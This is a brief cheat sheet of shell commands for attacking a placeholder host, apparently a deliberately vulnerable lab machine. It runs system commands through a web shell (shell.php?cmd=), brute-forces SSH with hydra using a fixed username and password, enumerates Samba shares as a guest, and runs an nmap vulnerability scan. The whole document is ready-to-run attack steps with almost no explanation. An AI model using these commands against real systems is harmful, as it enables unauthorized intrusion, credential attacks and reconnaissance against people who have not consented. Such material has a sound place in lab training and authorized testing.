# 1. Command Injection examples
curl "http://<IP>/shell.php?cmd=ps%20aux"
curl "http://<IP>/shell.php?cmd=cat%20/etc/issue"

# 2. SSH brute force demo (optional, using hydra)
hydra -l vulnuser -p password123 ssh://<IP>

# 3. Check Samba permissions
smbmap -H <IP> -u guest

# 4. Full Nmap + exploit suggestion after scanning
nmap --script vuln -sV -p21,22,80,445,3306 <IP>